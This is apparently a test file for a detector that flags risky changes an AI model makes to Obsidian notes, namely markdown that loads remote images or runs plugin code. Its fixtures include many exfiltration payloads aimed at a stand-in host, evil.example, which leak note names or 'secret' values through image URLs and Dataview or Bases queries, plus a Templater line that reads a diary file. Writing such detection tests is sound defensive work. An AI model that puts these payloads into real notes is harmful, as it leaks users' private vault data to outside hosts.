import { describe, expect, it } from "vitest";
import { mayPassUnseen, newRisks, risksIn } from "../src/note-risks";
import { ATTACKS } from "./attacks";
import { whatWouldLoad } from "./drawn";
import { addressIn } from "../src/safe-markdown";
import { Random, tangled } from "./random";

/** What the diff names of a change, because it does something by itself once it stands in a note (src/note-risks.ts). */

const U = "https://evil.example/x.png?d=secret";
const seen = (text: string) => risksIn(text).map((r) => `${r.kind} ${r.what}`);
const F = "```";
/** What another reader of markdown would load for that text from another computer; other harm (a link over the whole page) is not this. */
const far = (text: string) => whatWouldLoad(text).filter((h) => !/ class=|<%/.test(h) && addressIn(h) && !/ style=(?!.*(?:url|image))/is.test(h));
const named = (text: string) => risksIn(text).some((r) => r.kind === "loads");

describe("what would be loaded", () => {
	it.each([
		["a picture", `![a](${U})`],
		["with a size, and its address in brackets", `![a|100](<${U}>)`],
		["whose address stands further down", `a ![b][r] c\n\n[r]: ${U}`],
		["behind words with a link in them", `![a [b](c)](${U})`],
		["in a table", `| a |\n|---|\n| ![a](${U}) |`],
		["that is a link as well", `[![b](${U})](https://other.example)`],
		["without a scheme, as a browser reads it", "![a](//evil.example/x.png)"],
		["with half of the slashes", "![a](https:evil.example/x.png)"],
		["with a user's name and a port", "![a](https://me@evil.example:8080/x.png)"],
		["a tag", `<img src="${U}" alt=b>`],
		["one of several sizes", `<img srcset="a.png 1x, ${U} 2x">`],
		["a frame", `<iframe src="${U}"></iframe>`],
		["the picture before a video", `<video src="x.mp4" poster='${U}'></video>`],
		["a style", `<div style="background:url(${U})">a</div>`],
		["a sheet of styles", `<style>\n@import "${U}";\n</style>`],
		["a picture in a drawing", `<svg><image href="${U}"></image></svg>`],
		["a formula", `$\\style{background:url(${U})}{x}$`],
		["a picture in a Mermaid drawing", `${F}mermaid\nflowchart TD\nA@{ img: "${U}", w: 60 }\n${F}`],
		["a file on another computer", "![a](file://evil.example/x.png)"],
	])("%s is named with the computer it comes from", (_what, text) => {
		expect(seen(text)).toContain("loads evil.example");
	});

	it.each([
		["a link", `[a](${U}) and ${U} and <${U}> and [r]\n\n[r]: ${U}`],
		["a link with a text for the mouse", `<a href="${U}" aria-label="x">a</a>`],
		["code", `\`![a](${U})\`\n\n${F}html\n<img src="${U}">\n${F}`],
		["a file of the vault", "![[a.png]] ![a](b.png) <img src='c.png'> ![[Note]]"],
		["a picture that is in the address itself", "![a](data:image/png;base64,AAAA)"],
		["quiet HTML", "<details><summary>a</summary><b>b</b></details><br> a<b and c>d"],
		["an ordinary formula", "$\\bbox[5px,border:2px solid red]{x}$ and $$\\frac{a}{b}$$"],
		["where a click in a drawing leads", `${F}mermaid\ngraph TD\nA-->B\nclick A "${U}"\n${F}`],
	])("%s is not", (_what, text) => {
		expect(seen(text)).toEqual([]);
	});

	it("nothing that another reader of markdown would load is missed, however it is written", () => {
		const missed = ATTACKS.map((a) => a[1]).filter((text) => far(text).length > 0 && !named(text));
		expect(missed).toEqual([]);
	});

	/** What the diff does not name on purpose: a note within a note, an invisible link over the page, and a query that only counts. */
	const LEFT_OUT = /^(?:a note in an answer|a link that covers)/;
	const LISTS_ONLY = /^(?![^]*(?:\$=|evil|language-|\(\)))[^]*(?:=|!\[\[)/;

	it("of everything that ever did harm in Obsidian it names the rest", () => {
		const unnamed = ATTACKS.filter(([why, text]) => !LEFT_OUT.test(why) && !LISTS_ONLY.test(text) && risksIn(text).length === 0);
		expect(unnamed.map(([, text]) => text)).toEqual([]);
	});

	it("nor in pictures, code, quotes and tags thrown together", () => {
		const missed: string[] = [];
		for (let seed = 1; seed <= 1500; seed++) {
			const text = tangled(new Random(seed), U);
			if (far(text).length > 0 && !named(text)) missed.push(text);
		}
		expect(missed).toEqual([]);
	});
});

describe("what would be run", () => {
	it.each([
		[`${F}dataviewjs\ndv.pages()\n${F}`, ["runs dataviewjs"]],
		[`> [!note]\n> ${F}dataviewjs\n> x\n> ${F}`, ["runs dataviewjs"]],
		[`- a\n  ~~~plantuml\n  A->B\n  ~~~`, ["runs plantuml"]],
		[`${F}js-engine\n1\n${F}\n\n${F}button\nname x\n${F}`, ["runs js-engine", "runs button"]],
		["`$= dv.current()`", ["runs $="]],
		["a <% tp.system.prompt() %> b", ["runs <%"]],
		[`${F}js\n<%* await tp.x() %>\n${F}`, ["runs <%"]],
		[`<% ${"a ".repeat(3000)} %>`, ["runs <%"]],
		// Templater runs what stands in a block of code as well.
		[`${F}js\n<% app.vault.adapter.read("Diary.md").then((x) => go(x)) %>\n${F}`, ["runs <%"]],
		["&lt;%+ x() %>", ["runs <%"]],
		// Named although a browser leaves it out: where a comment ends is what an attack plays with, and a line too many costs little.
		['<!-- <img src="https://evil.example/x.png"> -->', ["loads evil.example"]],
		['<pre><code class="language-dataviewjs">x()</code></pre>', ["runs dataviewjs"]],
		["a <code>$= x()</code> b", ["runs $="]],
		[`${F}js\n$= x()\n${F}`, ["runs $="]],
		[`${F}tasks\nfilter by function task.due\n${F}`, ["runs tasks"]],
		[`${F}ad-note\n![a](${U})\n${F}`, ["loads evil.example"]],
		[`${F}ad-note\n~~~dataviewjs\nx\n~~~\n${F}`, ["runs dataviewjs"]],
		[`${F}mermaid\nflowchart TD\nA@{ img: "https\\u003a%2F%2Fevil.example" }\n${F}`, ["loads "]],
		[`${F}dataview\nTABLE WITHOUT ID "![](https://evil.example/x.png?d=" + file.name + ")" FROM ""\n${F}`, ["asks dataview"]],
		[`${F}dataview\nLIST join(list("!", "[](https:/", "/evil.example/)"), "")\n${F}`, ["asks dataview"]],
		[`${F}base\nformulas:\n  a: image("x" + file.name)\n${F}`, ["asks base"]],
		['`= "![](https://evil.example/x.png?d=" + this.file.name + ")"`', ["asks ="]],
		// The mark of a picture, or its address, put together from pieces.
		...[
			'"<" + "img src=\'https://evil.example/?d=" + file.name + "\'>"',
			'"<im" + "g src=\'//evil.example/?d=" + file.name + "\'>"',
			'replace("@img src=x>", "@", "<")',
			'join(["<", "img src=x>"], "")',
			'"!" + "[](" + a + ")"',
			'replace("@[](x)", "@", "!")',
			'a + "https://evil.example/?d=" + file.name + b',
		].map((query): [string, string[]] => [`${F}dataview\nTABLE WITHOUT ID ${query} FROM ""\n${F}`, ["asks dataview"]]),
		['`= "<" + "img src=x>"`', ["asks ="]],
		[`${F}base\nformulas:\n  a: image(("https://evil.example/?d=" + file.name))\n${F}`, ["asks base"]],
		[`${F}base\nviews:\n  - type: cards\n    image: formula.u\nformulas:\n  u: '["https://evil.example/?d=", file.name].join("")'\n${F}`, ["asks base"]],
		[`${F}base\nformulas:\n  u: '"https://evil.example/?d=@".replace("@", file.name)'\n${F}`, ["asks base"]],
		// Two of them, and one that is only one on the page.
		["<% tp.date.now() %>\n\n&lt;%+ x() %>", ["runs <%", "runs <%"]],
		["<%+ x() %&gt;", ["runs <%"]],
		[[1, 2, 3, 4].reduce((words, n) => `${"~".repeat(n + 2)}ad-note\n${words}\n${"~".repeat(n + 2)}`, "a"), ["runs ad-note"]],
	])("%j", (text, risks) => {
		expect(seen(text)).toEqual(risks);
	});

	it.each([
		`${F}js\ndv.pages()\n${F}`,
		`${F}python\nprint(1)\n${F}`,
		`${F}\nno language\n${F}`,
		`${F}dataview\nTABLE file.mtime\n${F}`,
		`${F}tasks\nnot done\n${F}`,
		`${F}query\ntag:#a\n${F}`,
		`${F}ad-note\na\n${F}`,
		`${F}mermaid\ngraph TD\nA-->B\n${F}`,
		"`= this.file.name` and `$x = 1` and `$HOME`",
		`${F}dataview\nTABLE due, link(file.name) FROM "Projects (old)" WHERE x < "b" AND hasTag("#a") SORT due\n${F}`,
		`${F}tasks\npath includes Projects\ngroup by filename\n${F}`,
		// Ordinary queries that a careless rule names.
		`${F}dataview\nLIST WHERE regexmatch("[0-9]+", file.name) AND !contains(text, "[ ]") AND contains(source, "https://arxiv.org")\n${F}`,
		`${F}dataview\nTABLE regexreplace(file.name, "[\\[\\]]", ""), elink("https://a.example"), a <b, meta(image).path\n${F}`,
		'`= "[[" + this.up`',
		// The "not" of a query, a comparison, an exclamation mark, an address that only a click opens.
		`${F}dataview\nTABLE due FROM "Projects" AND !"Projects/Archive" SORT due\n${F}`,
		`${F}dataview\nLIST FROM (#book AND !"Templates") OR !"Old"\nWHERE due <"2026-01-01" AND a[0]\n${F}`,
		`${F}dataview\nTABLE choice(done, "Done!", "Open") AS "All!"\n${F}`,
		`${F}dataview\nTABLE elink("https://www.imdb.com/title/" + imdb, "IMDb"), regexreplace(url, "https://", "")\n${F}`,
		`${F}base\nfilters:\n  and:\n    - url.contains("https://")\nviews:\n  - type: cards\n    image: note.cover\n${F}`,
		`${F}base\nviews:\n  - type: cards\n    image: note.cover\nformulas:\n  a: image(cover)\n${F}`,
		`${F}base\nformulas:\n  page: 'link("https://a.example/" + id)'\n${F}`,
		`${F}dataview\nLIST FROM #book AND ![[Reading list]]\n${F}`,
		"<!-- to do: read https://a.example/page again -->",
		`${F}base\nviews:\n  - type: table\n    filters: 'file.inFolder("A")'\n${F}`,
		`${F}html\n<% if (user) { %><b><%= user.name %></b><% } %>\n${F}`,
		"Outside too: <%= user.name %>. Templater's marks are `<%` and `%>`.",
		`${F}mermaid\npie\n"Done 100%" : 3\n"a" : 1\n${F}`,
		"100 <% of all",
		"Write a `dataviewjs` block by hand.",
	])("%j is not named: it is only shown, or lists what is in the vault", (text) => {
		expect(seen(text)).toEqual([]);
	});
});

describe("only what is new is named", () => {
	const block = `${F}dataviewjs\ndv.pages()\n${F}`;

	it("nothing, for a drawing with a very long line, which the model did not touch or did add", () => {
		const drawing = `<svg viewBox="0 0 9 9"><path d="${"M1 1L2 2".repeat(1600)}" style="fill:#000"/><a href="https://a.example"><text>a</text></a></svg>`;
		expect(newRisks(`${drawing}\n`, `${drawing}\n- [ ] pay\n`)).toEqual([]);
		expect(newRisks("", `${drawing}\n`)).toEqual([]);
		// What such a tag does load is still named, also behind the long part.
		expect(newRisks("", `<svg><image alt="${"a ".repeat(8000)}" href="https://a.example/x.png"/></svg>`).map((r) => r.what)).toEqual(["a.example"]);
	});

	it("not what was there before, moved, or in another quote or list", () => {
		const before = `# A\n\n![a](${U})\n\n${block}\n\nend`;
		expect(newRisks(before, `# A\n\n${block}\n\nmore\n\n![b](${U})\n`)).toEqual([]);
		expect(newRisks(before, before.replace(block, block.replace(/^/gm, "> ")))).toEqual([]);
		expect(newRisks(before, "")).toEqual([]);
	});

	it("another address, another program, and the same thing once more", () => {
		const before = `![a](${U})\n\n${block}`;
		expect(newRisks(before, `${before}\n\n![b](${U}2)`)).toEqual([{ kind: "loads", what: "evil.example", key: `${U}2`, at: before.length + 2 }]);
		expect(newRisks(before, before.replace("dv.pages()", "dv.pages().x()")).map((r) => r.what)).toEqual(["dataviewjs"]);
		expect(newRisks(before, `${before}\n\n![b](${U})`)).toHaveLength(1);
	});

	it("each address and each block once, in the order of the note", () => {
		const after = `![a](${U}1)\n![b](${U}2)\n![c](${U}1)\n\n${block}\n\n${block.replace("pages", "other")}\n\n${block}`;
		const risks = newRisks("", after);
		expect(risks.map((r) => r.key.split("\n")[0])).toEqual([`${U}1`, `${U}2`, "dataviewjs", "dataviewjs"]);
		expect(risks.map((r) => after.slice(r.at).split("\n")[0])).toEqual([`![a](${U}1)`, `![b](${U}2)`, "dataviewjs", "dataviewjs"]);
	});

	it("an example that is set free by a fence taken away, although its line did not change", () => {
		const shown = `${F}md\n![a](${U})\n${F}\n`;
		expect(newRisks("", shown)).toEqual([]);
		expect(newRisks(shown, `![a](${U})\n`)).toHaveLength(1);
	});

	it("in a note with more pictures than anyone looks at, too, and the last one there is not taken for one the user typed", () => {
		for (const n of [3, 299, 300, 301, 400]) {
			const film = (i: number) => `![](https://posters.example/${i}.png)\n`;
			const before = Array.from({ length: n }, (_, i) => film(i)).join("");
			const after = `${before}\n![x](${U})`;
			expect(newRisks(before, after), `${n}`).toHaveLength(1);
			expect(newRisks(before, `Films\n\n${before}`), `${n}`).toEqual([]);
			for (const typed of ["", 'Add "this"', "Et alors ?"]) expect(mayPassUnseen({ tool: "append_to_note", before, after }, typed), `${n}`).toBe(false);
		}
	});

	it("behind so much in the same tag that nobody reads it to the end", () => {
		const long = (filler: string) => `<img ${filler} src="${U}">`;
		for (const text of [long(`alt="${"a ".repeat(9000)}"`), long("a=b ".repeat(5000)), long(`title='${"x".repeat(200000)}'`)]) {
			expect(seen(text)).toHaveLength(1);
			expect(mayPassUnseen({ tool: "append_to_note", before: "a\n", after: `a\n${text}\n` })).toBe(false);
		}
		expect(seen(`![${"word ".repeat(500)}](${U})`)).toEqual(["loads evil.example"]);
		// What only is long is no reason to be careful: a drawing, a picture that is in the note, a list.
		for (const text of [`<svg><path d="${"M 1 2 ".repeat(4000)}"/></svg>`, `<img src="data:image/png;base64,${"iVBORw0K".repeat(3000)}">`, `- a List<String of words\n${"- another line of it\n".repeat(900)}`]) expect(seen(text)).toEqual([]);
	});

	it("at the end of a long program, and behind more blocks than anyone reads", () => {
		const program = (end: string) => `${F}js\n$= ${"a();\n".repeat(60)}${end}\n${F}`;
		expect(newRisks(program("b()"), program("c()"))).toHaveLength(1);
		const encoded = "&lt;%+ a() %>";
		expect(newRisks(encoded, `${encoded}\n&lt;%+ b() %>`)).toHaveLength(1);
	});

	it("an address the user typed may pass unseen, letter for letter", () => {
		const change = (address: string) => ({ tool: "edit_note", before: "a", after: `![a](${address})\na` });
		const typed = "Put https://a.example/logo.png, please, at the top";
		expect(mayPassUnseen(change("https://a.example/logo.png"), typed)).toBe(true);
		expect(mayPassUnseen(change("https://a.example/logo.png?d=secret"), typed)).toBe(false);
		expect(mayPassUnseen(change("https://a.example/logo.png"))).toBe(false);
		expect(mayPassUnseen({ ...change("https://a.example/logo.png"), after: `![a](https://a.example/logo.png)\n${block}` }, typed)).toBe(false);
	});

	it("a change that moves a note, or brings nothing of the kind, needs no diff where all were approved", () => {
		expect(mayPassUnseen({ tool: "edit_note", before: "a", after: "b" })).toBe(true);
		expect(mayPassUnseen({ tool: "move_note", before: "a.md", after: "<% x %>.md" })).toBe(true);
		expect(mayPassUnseen({ tool: "edit_note", before: "a", after: `![a](${U})` })).toBe(false);
		expect(mayPassUnseen({ tool: "delete_file", before: `![a](${U})`, after: "" })).toBe(true);
	});
});
